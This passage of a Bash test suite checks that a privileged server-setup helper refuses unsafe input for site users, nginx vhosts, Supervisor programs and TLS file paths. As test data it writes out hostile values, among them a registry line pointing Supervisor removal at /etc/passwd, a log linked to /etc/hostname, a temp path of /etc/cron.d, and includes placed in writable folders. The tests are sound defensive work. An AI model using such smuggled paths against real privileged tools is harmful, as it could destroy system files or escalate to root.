  refuse "site-user-create $name" "a site user needs an _ after its first letter, like shop_example: $name" site-user-create "$name" new.example
done
refuse "site-user-create docker" "reserved name, not a site user: docker" site-user-create docker docker.example
refuse "site-user-create admin" "reserved name, not a site user: admin" site-user-create admin admin.example
refuse "listed and there, without an _" "a site user needs an _ after its first letter, like shop_example: shopexample" run-as shopexample
refuse "redis-create without an _" "needs an _ after its first letter" redis-create shopexample
refuse "vhost-write without an _" "needs an _ after its first letter" vhost-write plain.example shopexample 8.4
refuse "a socket of a user without an _" "invalid PHP-FPM socket" vhost-set-socket plain.example /run/php/php8.4-fpm.sock /run/php/php8.4-fpm-shopexample.sock

echo "== vhost: nginx follows only the site's own links"
ok "disable_symlinks in the site's home" "      root /srv/eeploi/shop_example/shop.example/current/public;
      # nginx follows a link in the site only when the link and its target have the same owner.
      disable_symlinks if_not_owner from=/srv/eeploi/shop_example;" vhost-write shop.example shop_example 8.4
call vhost-write shop.example shop_example 8.4
if [ "$(grep -c 'disable_symlinks' <<< "$OUT")" -eq 1 ]; then pass; else failure "disable_symlinks once, in the HTTPS server" "$OUT"; fi

echo "== site-user-create: the domain check and the registry under one lock"
# A dry run takes no lock; the order in the file is what counts.
sed -n '/^  site-user-create)$/,/^  run-as)$/p' "$HELPER" > "$WORK/site-user-create.txt"
lock_line=$(grep -n 'registry_lock$' "$WORK/site-user-create.txt" | head -1 | cut -d: -f1)
check_line=$(grep -n 'registry_find "DOMAIN=' "$WORK/site-user-create.txt" | cut -d: -f1)
write_line=$(grep -n '^      registry_write$' "$WORK/site-user-create.txt" | cut -d: -f1)
# shellcheck disable=SC2016 # the literal $ETC and $1 of the helper's own line
undo_line=$(grep -n 'rm -f "\$ETC/sites/\$1"' "$WORK/site-user-create.txt" | cut -d: -f1)
unlock_line=$(grep -n '^    registry_unlock$' "$WORK/site-user-create.txt" | cut -d: -f1)
if [ -n "$lock_line" ] && [ "$lock_line" -lt "$check_line" ] && [ "$check_line" -lt "$write_line" ] \
  && [ "$write_line" -lt "$undo_line" ] && [ "$undo_line" -lt "$unlock_line" ]; then pass; else
  failure "site-user-create: lock, domain check, write, undo, unlock in that order" "$lock_line $check_line $write_line $undo_line $unlock_line"; fi
check "registry_edit takes the same lock" grep -q '^  registry_lock$' "$HELPER"

echo "== Supervisor program names: one site each"
cp -p "$WORK/etc-sites/sites/shop_other" "$WORK/shop_other.saved"
printf 'DOMAIN=shop.example-x.example\n' > "$WORK/etc-sites/sites/shop_other"
IN='id' refuse "a program with a dot after the domain" "after eeploi-shop.example- only a-z, 0-9 and -: eeploi-shop.example-x.example-worker" \
  supervisor-write eeploi-shop.example-x.example-worker shop_example "$SITE/current" 1
IN='id' ok "the longer domain's own program" "write: /etc/supervisor/conf.d/eeploi-shop.example-x.example-worker.conf (644)" \
  supervisor-write eeploi-shop.example-x.example-worker shop_other /srv/eeploi/shop_other/shop.example-x.example/current 1
printf 'DOMAIN=shop.example-x\n' > "$WORK/etc-sites/sites/shop_other"
IN='id' refuse "a program that fits two listed domains" "eeploi-shop.example-x-worker also fits site user shop_other (shop.example-x)" \
  supervisor-write eeploi-shop.example-x-worker shop_example "$SITE/current" 1
IN='id' refuse "the other side of it" "eeploi-shop.example-x-worker also fits site user shop_example (shop.example)" \
  supervisor-write eeploi-shop.example-x-worker shop_other /srv/eeploi/shop_other/shop.example-x/current 1
IN='id' ok "a program that fits one domain" "write: /etc/supervisor/conf.d/eeploi-shop.example-horizon.conf (644)" \
  supervisor-write eeploi-shop.example-horizon shop_example "$SITE/current" 1
IN='id' refuse "a program name with an underscore" "invalid program" supervisor-write eeploi-shop.example-a_b shop_example "$SITE/current" 1
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-a.conf\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-b.conf\n' \
  > "$WORK/etc-sites/sites/shop_other"
ok "supervisor-remove-site removes the listed programs and their .paused copies" "run: rm -f /etc/supervisor/conf.d/eeploi-other.example-a.conf /etc/supervisor/conf.d/eeploi-other.example-a.conf.paused
run: rm -f /etc/supervisor/conf.d/eeploi-other.example-b.conf /etc/supervisor/conf.d/eeploi-other.example-b.conf.paused" supervisor-remove-site other.example
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-a.conf\nSUPERVISOR=/etc/passwd\n' > "$WORK/etc-sites/sites/shop_other"
call supervisor-remove-site other.example
if [ "$CODE" -eq 64 ] && [[ $OUT != *"rm -f"* ]]; then pass; else failure "supervisor-remove-site checks every line before it removes one" "exit $CODE
$OUT"; fi
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-a.conf\n' > "$WORK/etc-sites/sites/shop_other"
AS=ploi refuse "supervisor-resume of a site's program from ploi" "run through sudo as the deploy user eeploi" \
  supervisor-resume /etc/supervisor/conf.d/eeploi-other.example-a.conf
AS=forge refuse "supervisor-pause of a site's program from forge" "run through sudo as the deploy user eeploi" \
  supervisor-pause /etc/supervisor/conf.d/eeploi-other.example-a.conf
ok "supervisor-resume of a site's program by the deploy user" "run: mv /etc/supervisor/conf.d/eeploi-other.example-a.conf.paused /etc/supervisor/conf.d/eeploi-other.example-a.conf" \
  supervisor-resume /etc/supervisor/conf.d/eeploi-other.example-a.conf
AS=ploi refuse "ploi no longer resumes its own worker" "run through sudo as the deploy user eeploi" supervisor-resume /etc/supervisor/conf.d/worker-233475.conf
AS=forge refuse "forge no longer pauses its own daemon" "run through sudo as the deploy user eeploi" supervisor-pause /etc/supervisor/conf.d/daemon-12.conf
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-a.conf\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-b.conf\n' \
  > "$WORK/etc-sites/sites/shop_other"
lacks "supervisor-remove-site leaves no SUPERVISOR line" "SUPERVISOR=" supervisor-remove-site other.example
ok "supervisor-remove-site writes the registry" "write: $WORK/etc-sites/sites/shop_other (644)" supervisor-remove-site other.example
lacks "supervisor-remove-site never by name prefix" "eeploi-shop.example" supervisor-remove-site shop.example
lacks "supervisor-remove-site of a site without programs" "rm -f" supervisor-remove-site shop.example
lacks "supervisor-remove-site of an unlisted domain" "rm -f" supervisor-remove-site unlisted.example
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/passwd\n' > "$WORK/etc-sites/sites/shop_other"
refuse "supervisor-remove-site removes only Supervisor configs" "invalid Supervisor config in" supervisor-remove-site other.example
cp -p "$WORK/shop_other.saved" "$WORK/etc-sites/sites/shop_other"

echo "== vhost-set-root: a site user's path only for its own domain"
ok "into the site's own folder" "root $SITE/current/public;" vhost-set-root shop.example /home/ploi/shop.example/public "$SITE/current/public"
refuse "into another site's home" "site user shop_other is for other.example, not shop.example" \
  vhost-set-root shop.example /home/ploi/x/public /srv/eeploi/shop_other/other.example/current/public
refuse "into another domain's folder of the site" "not in /srv/eeploi/shop_example/shop.example" \
  vhost-set-root shop.example /home/ploi/x/public /srv/eeploi/shop_example/other.example/current/public
refuse "into the site's home itself" "not in /srv/eeploi/shop_example/shop.example" \
  vhost-set-root shop.example /home/ploi/x/public /srv/eeploi/shop_example/public
refuse "from another site's home" "site user shop_other is for other.example, not shop.example" \
  vhost-set-root shop.example /srv/eeploi/shop_other/other.example/current/public "$SITE/current/public"
ok "between panel homes, as before" "root /home/eeploi/example.com/current/public;" \
  vhost-set-root example.com /home/ploi/example.com/public /home/eeploi/example.com/current/public

echo "== every subcommand: the deploy user only"
GATE="run through sudo as the deploy user eeploi"
for as in ploi forge; do
  panel=forge
  [ "$as" = ploi ] || panel=ploi
  AS=$as refuse "vhost-write from $as" "$GATE" vhost-write shop.example shop_example 8.4
  AS=$as refuse "php-pool-write from $as" "$GATE" "${POOL[@]}"
  IN='id' AS=$as refuse "supervisor-write from $as" "$GATE" "${SUP[@]}"
  IN=$CRON_LINE AS=$as refuse "cron-write from $as" "$GATE" cron-write shop_example
  AS=$as refuse "cron-remove from $as" "$GATE" cron-remove shop_example
  AS=$as refuse "env-install from $as" "$GATE" env-install "/home/$panel/a/.env" "$SITE/.env" shop_example
  AS=$as refuse "storage-copy from $as" "$GATE" storage-copy "/home/$panel/a/storage" "$SITE/storage" shop_example
  AS=$as refuse "db-create socket login from $as" "$GATE" db-create mysql shop_example shop_example socket
  AS=$as refuse "vhost-set-root into a site home from $as" "$GATE" \
    vhost-set-root shop.example /home/forge/x/public "$SITE/current/public"
  AS=$as refuse "supervisor-remove from $as" "$GATE" supervisor-remove eeploi-shop.example-a
  AS=$as refuse "vhost-enable from $as" "$GATE" vhost-enable example.com
  IN=$PW AS=$as refuse "db-create password login from $as" "$GATE" db-create mysql shop shop password
  IN=$'0 3 * * * ploi php /home/ploi/a/artisan x\n' AS=$as refuse "crontab-remove-lines from $as" "$GATE" crontab-remove-lines example.com
  AS=$as refuse "crontab-restore from $as" "$GATE" crontab-restore example.com
  AS=$as refuse "firewall-close-22 from $as" "$GATE" firewall-close-22
  AS=$as refuse "server-reboot from $as" "$GATE" server-reboot
done
printf 'DOMAIN=other.example\nSUPERVISOR=/etc/supervisor/conf.d/eeploi-other.example-a.conf\n' > "$WORK/etc-sites/sites/shop_other"
AS=ploi refuse "supervisor-remove of a listed program from ploi" "$GATE" supervisor-remove eeploi-other.example-a
AS=ploi refuse "supervisor-remove-site from ploi" "$GATE" supervisor-remove-site other.example
cp -p "$WORK/shop_other.saved" "$WORK/etc-sites/sites/shop_other"

echo "== vhost-set-root: a Ploi or Forge vhost moved into a site home gets disable_symlinks"
NEW_ROOT="$SITE/current/public"
OWN_LINE="disable_symlinks if_not_owner from=/srv/eeploi/shop_example;"
# Ploi: one server block for port 80 and 443.
cat > "$WORK/vhost-ploi" <<'VHOST'
server {
    listen 80;
    listen [::]:80;
    listen 443 ssl http2;
    server_name shop.example;
    root /home/ploi/shop.example/public;
    index index.php;
    location / {
        try_files $uri $uri/ /index.php?$query_string;
    }
}
VHOST
# Forge: a redirect on port 80, the site on 443.
cat > "$WORK/vhost-forge" <<'VHOST'
server {
    listen 80;
    server_name shop.example;
    return 301 https://$host$request_uri;
}
server {
    listen 443 ssl;
    server_name shop.example;
    root /home/forge/shop.example/public;
}
VHOST
VHOST="$WORK/vhost-ploi" ok "ploi vhost: the root, then disable_symlinks" "      root $NEW_ROOT;
      $OWN_LINE
      index index.php;" vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-ploi" ok "ploi vhost: the rest stays" "      listen 443 ssl http2;
      server_name shop.example;" vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-ploi" ok "ploi vhost: nginx -t" "run: nginx -t" vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-forge" ok "forge vhost: in the 443 block" "      listen 443 ssl;
      server_name shop.example;
      root $NEW_ROOT;
      $OWN_LINE
  }" vhost-set-root shop.example /home/forge/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-forge" call vhost-set-root shop.example /home/forge/shop.example/public "$NEW_ROOT"
if [ "$(grep -c disable_symlinks <<< "$OUT")" -eq 1 ]; then pass; else failure "forge vhost: disable_symlinks once" "$OUT"; fi
# Run again on the result: still one root line and one disable_symlinks.
VHOST="$WORK/vhost-ploi" call vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
sed -n 's/^  //p' <<< "$OUT" | sed '/^write:/d;/^run:/d' > "$WORK/vhost-moved"
VHOST="$WORK/vhost-moved" call vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
if [ "$CODE" -eq 0 ] && [ "$(grep -c disable_symlinks <<< "$OUT")" -eq 1 ] && [ "$(grep -c "root $NEW_ROOT;" <<< "$OUT")" -eq 1 ]; then pass; else
  failure "run again: one root and one disable_symlinks" "$OUT"; fi
VHOST="$WORK/vhost-moved" lacks "back to the panel home: eeploi's line goes" "disable_symlinks" \
  vhost-set-root shop.example "$NEW_ROOT" /home/ploi/shop.example/public
VHOST="$WORK/vhost-moved" ok "back to the panel home: the old root" "      root /home/ploi/shop.example/public;" \
  vhost-set-root shop.example "$NEW_ROOT" /home/ploi/shop.example/public
printf 'server {\n    listen 80;\n    root /home/ploi/shop.example/public;\n}\n' > "$WORK/vhost-port80"
VHOST="$WORK/vhost-port80" refuse "a root outside a 443 block" "the root line is not in a server block on port 443, disable_symlinks can't be placed" \
  vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
printf 'server {\n    listen 443 ssl;\n    disable_symlinks off;\n    root /home/ploi/shop.example/public;\n}\n' > "$WORK/vhost-own-symlinks"
VHOST="$WORK/vhost-own-symlinks" refuse "a vhost with its own disable_symlinks" "the vhost has a disable_symlinks line of its own" \
  vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
printf 'server {\n    listen 443 ssl;\n    root /home/ploi/shop.example/public;\n}\nserver {\n    listen 443 ssl;\n    root /home/ploi/shop.example/public;\n}\n' > "$WORK/vhost-two-roots"
VHOST="$WORK/vhost-two-roots" refuse "two root lines" "expected one 'root /home/ploi/shop.example/public;' line in the vhost, found 2" \
  vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-forge" refuse "no root line" "expected one 'root /home/ploi/other/public;' line in the vhost, found 0" \
  vhost-set-root shop.example /home/ploi/other/public "$NEW_ROOT"
printf 'server {\n    listen 443 ssl;\n    # root /home/ploi/shop.example/public;\n    root /home/ploi/shop.example/public;\n}\n' > "$WORK/vhost-comment"
VHOST="$WORK/vhost-comment" ok "a commented root line is not the root" "    # root /home/ploi/shop.example/public;
      root $NEW_ROOT;" vhost-set-root shop.example /home/ploi/shop.example/public "$NEW_ROOT"
VHOST="$WORK/vhost-ploi" ok "between panel homes: no disable_symlinks" "      root /home/eeploi/shop.example/current/public;
      index index.php;" vhost-set-root shop.example /home/ploi/shop.example/public /home/eeploi/shop.example/current/public

echo "== vhost-set-root: vhosts that try to steer where disable_symlinks goes"
OLD_ROOT=/home/ploi/shop.example/public
printf 'server {\n    listen 443 ssl;\n    add_header X-Note "a#b";\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-quoted-hash"
VHOST="$WORK/vhost-quoted-hash" refuse "a quoted #" "a vhost line with a quote and a {, } or # can't be read safely" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen 80;\n    location /a { return 200 "}"; }\n    root %s;\n}\nserver {\n    listen 443 ssl;\n}\n' "$OLD_ROOT" > "$WORK/vhost-quoted-brace"
VHOST="$WORK/vhost-quoted-brace" refuse "a quoted }" "a vhost line with a quote and a {, } or # can't be read safely" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf "server {\n    # Ploi's settings {\n    listen 443 ssl;\n    root %s;\n}\n" "$OLD_ROOT" > "$WORK/vhost-quote-in-comment"
VHOST="$WORK/vhost-quote-in-comment" ok "a quote only in a comment is fine" "      root $NEW_ROOT;
      $OWN_LINE" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen 443 ssl;\n    server_name shop.example;\n}\nserver\n{\n    listen 80;\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-split-server"
VHOST="$WORK/vhost-split-server" refuse "server and { on two lines: the port-80 server is its own block" \
  "the root line is not in a server block on port 443" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen 8443 ssl;\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-8443"
VHOST="$WORK/vhost-8443" refuse "listen 8443 is not port 443" "the root line is not in a server block on port 443" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen [::]:4430;\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-4430"
VHOST="$WORK/vhost-4430" refuse "listen 4430 is not port 443" "the root line is not in a server block on port 443" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen 127.0.0.1:443 ssl http2;\n    listen [::]:443;\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-443-address"
VHOST="$WORK/vhost-443-address" ok "listen on an address, port 443" "      root $NEW_ROOT;
      $OWN_LINE" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
# shellcheck disable=SC2016 # nginx's own $request_uri
printf 'server {\n    listen 443 ssl;\n    server_name www.shop.example;\n    return 301 https://shop.example$request_uri;\n}\nserver {\n    listen 443 ssl;\n    server_name shop.example;\n    root %s;\n}\n' "$OLD_ROOT" > "$WORK/vhost-two-443"
VHOST="$WORK/vhost-two-443" ok "two 443 servers: in the one with the root" "      server_name shop.example;
      root $NEW_ROOT;
      $OWN_LINE
  }" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
printf 'server {\n    listen 443 ssl;\n    location / {\n        root %s;\n    }\n    location /files {\n        alias /home/ploi/files;\n    }\n}\n' "$OLD_ROOT" > "$WORK/vhost-root-in-location"
VHOST="$WORK/vhost-root-in-location" refuse "a root inside a location" "the root line is not at the top level of its server block" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
# shellcheck disable=SC2016 # nginx's own $host
printf 'server {\n    listen 443 ssl;\n    if ($host = shop.example) {\n        root %s;\n    }\n}\n' "$OLD_ROOT" > "$WORK/vhost-root-in-if"
VHOST="$WORK/vhost-root-in-if" refuse "a root inside an if" "the root line is not at the top level of its server block" \
  vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"
VHOST="$WORK/vhost-root-in-location" ok "between panel homes, a root in a location may stay" "root /home/eeploi/shop.example/current/public;" \
  vhost-set-root shop.example "$OLD_ROOT" /home/eeploi/shop.example/current/public

echo "== vhost-set-root: what the vhost includes and logs to stays root's"
# The nginx folder is $WORK (next to nginx-default.conf), the log folder $WORK/log-nginx. The tests own
# both, which stands in for root.
mkdir -p "$WORK/ploi/shop.example/before" "$WORK/log-nginx/dir.log" "$WORK/open-dir" "$WORK/open-parent/inner" "$WORK/open-empty" "$WORK/open-logs"
chmod 755 "$WORK/ploi" "$WORK/ploi/shop.example" "$WORK/ploi/shop.example/before" "$WORK/log-nginx" "$WORK/open-parent/inner"
chmod 777 "$WORK/open-dir" "$WORK/open-parent" "$WORK/open-empty" "$WORK/open-logs"
printf 'fastcgi_param A b;\n' > "$WORK/fastcgi_params"
printf 'add_header X-A b;\n' > "$WORK/ploi/shop.example/before/headers"
printf 'add_header X-B b;\n' > "$WORK/ploi/shop.example/before/more"
printf 'add_header X-C c;\n' > "$WORK/open-dir/x.conf"
printf 'add_header X-C c;\n' > "$WORK/open-parent/inner/x.conf"
printf 'add_header X-C c;\n' > "$WORK/group-writable.conf"
chmod 664 "$WORK/group-writable.conf"
ln -s "$WORK/fastcgi_params" "$WORK/linked.conf"
printf 'include %s/open-dir/x.conf;\n' "$WORK" > "$WORK/nested-open.conf"
printf 'include fastcgi_params;\n' > "$WORK/nested-closed.conf"
printf 'include loop.conf;\n' > "$WORK/loop.conf"
ln -s /etc/hostname "$WORK/log-nginx/linked.log"
# paths_vhost <lines>: a vhost with the root and these lines in its server block.
paths_vhost() { printf 'server {\n    listen 443 ssl;\n    root %s;\n%s\n}\n' "$OLD_ROOT" "$1" > "$WORK/vhost-paths"; }
set_root() { VHOST="$WORK/vhost-paths" "$1" "$2" "$3" vhost-set-root shop.example "$OLD_ROOT" "$NEW_ROOT"; }
paths_vhost "    include fastcgi_params;
    include $WORK/ploi/shop.example/before/*;
    location ~ \\.php\$ { include $WORK/nested-closed.conf; }
    access_log off;
    access_log $WORK/log-nginx/shop.example-access.log combined;
    error_log $WORK/log-nginx/shop.example-error.log error;
    error_log stderr;"
set_root ok "Ploi's includes and logs, all root's" "root $NEW_ROOT;"
paths_vhost "    include $WORK/ploi/shop.example/nothing-yet/*;"
set_root refuse "a wildcard in a folder that is missing" "a vhost include in a folder that is not root-owned"
paths_vhost "    include $WORK/ploi/shop.example/before/none-*;"
set_root ok "a wildcard that matches nothing, in a closed folder" "root $NEW_ROOT;"
paths_vhost "    include $WORK/open-dir/x.conf;"
set_root refuse "an include in a folder others may write" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    include $WORK/open-parent/inner/x.conf;"
set_root refuse "an include below a folder others may write" "($WORK/open-parent)"
paths_vhost "    include $WORK/open-empty/*;"
set_root refuse "a wildcard in an open folder that matches nothing yet" "a vhost include in a folder that is not root-owned"
paths_vhost "    include $WORK/group-writable.conf;"
set_root refuse "an include its group may write" "a vhost include that is not root-owned, or open to group or others: $WORK/group-writable.conf"
paths_vhost "    include linked.conf;"
set_root refuse "an include that is a link" "a vhost include that is not root-owned, or open to group or others: $WORK/linked.conf"
paths_vhost "    include /home/ploi/shop.example/nginx.conf;"
set_root refuse "an include outside the nginx folder" "a vhost include outside $WORK: /home/ploi/shop.example/nginx.conf"
paths_vhost "    include $WORK/ploi/../open-dir/x.conf;"
set_root refuse "an include with .." "a vhost include with . or ..: $WORK/ploi/../open-dir/x.conf"
paths_vhost "    include $WORK/*/x.conf;"
set_root refuse "a wildcard in the folder of an include" "a vhost include with a wildcard in its folder"
paths_vhost "    include \"$WORK/fastcgi_params\";
    include 'fastcgi_params';"
set_root ok "a quoted include is read like nginx reads it" "root $NEW_ROOT;"
paths_vhost "    include \"$WORK/open-dir/x.conf\";"
set_root refuse "a quoted include is checked too" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    include \"$WORK/fast\"\"cgi_params\";"
set_root refuse "an include of more than one quoted part" "a vhost include that can't be read safely"
paths_vhost "    include"$'\r'"$WORK/open-dir/x.conf;"
set_root refuse "a carriage return splits words, as in nginx" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    access_log"$'\r'"/home/ploi/shop.example/access.log;"
set_root refuse "a carriage return before a log" "a vhost log outside $WORK/log-nginx: /home/ploi/shop.example/access.log"
paths_vhost "    include fastcgi_params;"$'\r'"
    access_log $WORK/log-nginx/shop.example-access.log;"$'\r'
set_root ok "Windows line endings" "root $NEW_ROOT;"
paths_vhost "    include fastcgi_params;"$'\r'"
    include $WORK/open-dir/x.conf;"$'\r'
set_root refuse "Windows line endings are checked too" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    include"$'\r\r'"$WORK/open-dir/x.conf;"
set_root refuse "two carriage returns in a row" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    include $WORK/nested-open.conf;"
set_root refuse "an include that includes an open file" "a vhost include in a folder that is not root-owned, or open to group or others: $WORK/open-dir/x.conf"
paths_vhost "    include $WORK/loop.conf;"
set_root refuse "an include that includes itself" "vhost includes nested deeper than 8"
paths_vhost "    include
        $WORK/open-dir/x.conf;"
set_root refuse "an include over two lines" "a vhost include in a folder that is not root-owned"
paths_vhost "    location / { try_files \$uri /index.php; } include $WORK/open-dir/x.conf;"
set_root refuse "an include after a } on the same line" "a vhost include in a folder that is not root-owned"
paths_vhost "    add_header X-Note \"a#b\"; include $WORK/open-dir/x.conf;"
VHOST="$WORK/vhost-paths" refuse "a quote and a # on one line" "a vhost line with a quote and a # can't be read safely" \
  vhost-set-root shop.example "$OLD_ROOT" /home/eeploi/shop.example/current/public
paths_vhost "    # include $WORK/open-dir/x.conf;"
set_root ok "an include in a comment" "root $NEW_ROOT;"
paths_vhost "    access_log /home/ploi/shop.example/access.log;"
set_root refuse "a log outside the log folder" "a vhost log outside $WORK/log-nginx: /home/ploi/shop.example/access.log"
paths_vhost "    error_log logs/error.log;"
set_root refuse "a relative log" "a vhost log that can't be read safely: logs/error.log"
paths_vhost "    access_log $WORK/log-nginx/a*.log;"
set_root refuse "a log with a wildcard" "a vhost log with a wildcard: $WORK/log-nginx/a*.log"
paths_vhost "    error_log $WORK/log-nginx/linked.log;"
set_root refuse "a log that is a link" "a vhost log that is a link or not a file: $WORK/log-nginx/linked.log"
paths_vhost "    access_log $WORK/log-nginx/dir.log;"
set_root refuse "a log that is a folder" "a vhost log that is a link or not a file: $WORK/log-nginx/dir.log"
paths_vhost "    access_log $WORK/open-logs/a.log;"
LOGS="$WORK/open-logs" set_root refuse "a log folder others may write" "a vhost log in a folder that is not root-owned"
paths_vhost "    access_log \"$WORK/log-nginx/shop.example-access.log\";
    error_log '/home/ploi/shop.example/error.log';"
set_root refuse "a quoted log is checked too" "a vhost log outside $WORK/log-nginx: /home/ploi/shop.example/error.log"
paths_vhost "    access_log \"$WORK/log-nginx/shop.example-access.log\";"
set_root ok "a quoted log is read like nginx reads it" "root $NEW_ROOT;"
mkdir -p "$WORK/ssl/shop.example" "$WORK/ssl-open"
chmod 755 "$WORK/ssl" "$WORK/ssl/shop.example"
chmod 775 "$WORK/ssl-open"
for f in shop.example/server.crt shop.example/server.key dhparam.pem passwords htpasswd; do printf 'x\n' > "$WORK/ssl/$f"; done
chmod 600 "$WORK/ssl/shop.example/server.key"
printf 'x\n' > "$WORK/ssl-open/server.crt"
printf 'x\n' > "$WORK/ssl/open.key"
chmod 606 "$WORK/ssl/open.key"
ln -s "$WORK/ssl/shop.example/server.crt" "$WORK/ssl/linked.crt"
paths_vhost "    ssl_certificate $WORK/ssl/shop.example/server.crt;
    ssl_certificate_key ssl/shop.example/server.key;
    ssl_dhparam \"$WORK/ssl/dhparam.pem\";
    ssl_password_file $WORK/ssl/passwords;
    location / { auth_basic_user_file $WORK/ssl/htpasswd; }"
set_root ok "certificates, keys and password files, all root's" "root $NEW_ROOT;"
paths_vhost "    ssl_certificate /etc/letsencrypt/live/shop.example/fullchain.pem;"
set_root refuse "a certbot certificate" "a vhost ssl_certificate outside $WORK: /etc/letsencrypt/live/shop.example/fullchain.pem"
paths_vhost "    ssl_certificate_key /etc/letsencrypt/live/shop.example/privkey.pem;"
set_root refuse "a certbot key" "a vhost ssl_certificate_key outside $WORK: /etc/letsencrypt/live/shop.example/privkey.pem"
paths_vhost "    ssl_certificate $WORK/ssl-open/server.crt;"
set_root refuse "a certificate in a folder its group may write" \
  "a vhost ssl_certificate in a folder that is not root-owned, or open to group or others: $WORK/ssl-open/server.crt ($WORK/ssl-open)"
paths_vhost "    ssl_certificate_key $WORK/ssl/open.key;"
set_root refuse "a key others may write" "a vhost ssl_certificate_key that is not root-owned, or open to group or others: $WORK/ssl/open.key"
paths_vhost "    ssl_certificate $WORK/ssl/linked.crt;"
set_root refuse "a certificate that is a link" "a vhost ssl_certificate that is not root-owned, or open to group or others: $WORK/ssl/linked.crt"
paths_vhost "    ssl_certificate $WORK/ssl/*.crt;"
set_root refuse "a certificate with a wildcard" "a vhost ssl_certificate with a wildcard: $WORK/ssl/*.crt"
paths_vhost "    ssl_certificate \$ssl_server_name.crt;"
set_root refuse "a certificate named by a variable" "a vhost ssl_certificate that can't be read safely"
paths_vhost "    ssl_dhparam /home/ploi/dhparam.pem;"
set_root refuse "a dhparam outside the nginx folder" "a vhost ssl_dhparam outside $WORK: /home/ploi/dhparam.pem"
paths_vhost "    ssl_dhparam $WORK/group-writable.conf;"
set_root refuse "a dhparam its group may write" "a vhost ssl_dhparam that is not root-owned, or open to group or others: $WORK/group-writable.conf"
paths_vhost "    ssl_password_file /home/ploi/passwords;"
set_root refuse "a password file outside the nginx folder" "a vhost ssl_password_file outside $WORK: /home/ploi/passwords"
paths_vhost "    ssl_password_file $WORK/ssl/missing;"
set_root refuse "a password file that isn't there" "a vhost ssl_password_file that is not root-owned, or open to group or others: $WORK/ssl/missing"
paths_vhost "    location / { auth_basic_user_file /srv/eeploi/shop_example/shop.example/.htpasswd; }"
set_root refuse "basic auth from a site's own folder" "a vhost auth_basic_user_file outside $WORK: /srv/eeploi/shop_example/shop.example/.htpasswd"
paths_vhost "    location / { auth_basic_user_file $WORK/open-dir/x.conf; }"
set_root refuse "basic auth from a folder others may write" "a vhost auth_basic_user_file in a folder that is not root-owned"
paths_vhost "    ssl_trusted_certificate $WORK/ssl/shop.example/server.crt;
    ssl_client_certificate ssl/shop.example/server.crt;
    ssl_session_ticket_key $WORK/ssl/shop.example/server.key;
    location / { proxy_ssl_certificate $WORK/ssl/shop.example/server.crt; proxy_ssl_certificate_key $WORK/ssl/shop.example/server.key; }
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_session_cache shared:SSL:10m;
    ssl_stapling on;
    proxy_ssl_server_name on;"
set_root ok "the other file directives, all root's, and ssl_ settings that name no file" "root $NEW_ROOT;"
for directive in ssl_trusted_certificate ssl_client_certificate ssl_crl ssl_stapling_file ssl_session_ticket_key ssl_key_log \
  proxy_ssl_certificate proxy_ssl_certificate_key proxy_ssl_trusted_certificate proxy_ssl_password_file grpc_ssl_certificate_key \
  uwsgi_ssl_certificate auth_jwt_key_file ssl_future_thing_file; do
  paths_vhost "    location / { $directive /home/ploi/shop.example/x.pem; }"
  set_root refuse "$directive outside the nginx folder" "a vhost $directive outside $WORK: /home/ploi/shop.example/x.pem"
done
paths_vhost "    proxy_ssl_trusted_certificate $WORK/ssl-open/server.crt;"
set_root refuse "a proxy CA in a folder its group may write" "a vhost proxy_ssl_trusted_certificate in a folder that is not root-owned"
paths_vhost "    auth_jwt_key_file $WORK/ssl/open.key;"
set_root refuse "a JWT key others may write" "a vhost auth_jwt_key_file that is not root-owned, or open to group or others: $WORK/ssl/open.key"
for line in 'proxy_temp_path /etc/cron.d' 'client_body_temp_path /tmp/body' 'fastcgi_cache_path /var/cache/nginx/shop levels=1:2 keys_zone=shop:10m' \
